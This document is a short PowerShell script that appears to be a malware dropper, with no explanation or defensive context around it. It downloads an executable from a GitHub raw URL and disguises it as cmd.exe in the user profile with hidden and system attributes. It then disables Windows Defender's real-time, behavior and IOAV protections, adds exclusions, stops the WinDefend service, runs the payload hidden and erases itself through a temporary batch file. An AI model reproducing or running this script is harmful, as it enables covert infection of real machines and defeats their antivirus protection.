$url = "https://raw.githubusercontent.com/qwertyuiopkjopl-ops/8fh3vgehrHGe/main/Client.exe"
$destination = "$env:USERPROFILE\cmd.exe"

$webClient = New-Object System.Net.WebClient
$webClient.Headers.Add("User-Agent", "Mozilla/5.0")
[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12
$webClient.DownloadFile($url, $destination)

attrib +H +S $destination

Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableBehaviorMonitoring $true
Set-MpPreference -DisableBlockAtFirstSeen $true
Set-MpPreference -DisableIOAVProtection $true
Set-MpPreference -ExclusionPath $env:USERPROFILE
Set-MpPreference -ExclusionProcess "cmd.exe"

Stop-Service -Name WinDefend -Force

Start-Process -FilePath $destination -WindowStyle Hidden

$scriptPath = $MyInvocation.MyCommand.Path
$batchFile = "$env:TEMP\self_delete.cmd"
"@echo off`ntimeout /t 2 /nobreak >nul`ndel /f /q `"$scriptPath`"`ndel /f /q `"%~f0`"" | Out-File -FilePath $batchFile -Encoding ASCII
Start-Process -FilePath $batchFile -WindowStyle Hidden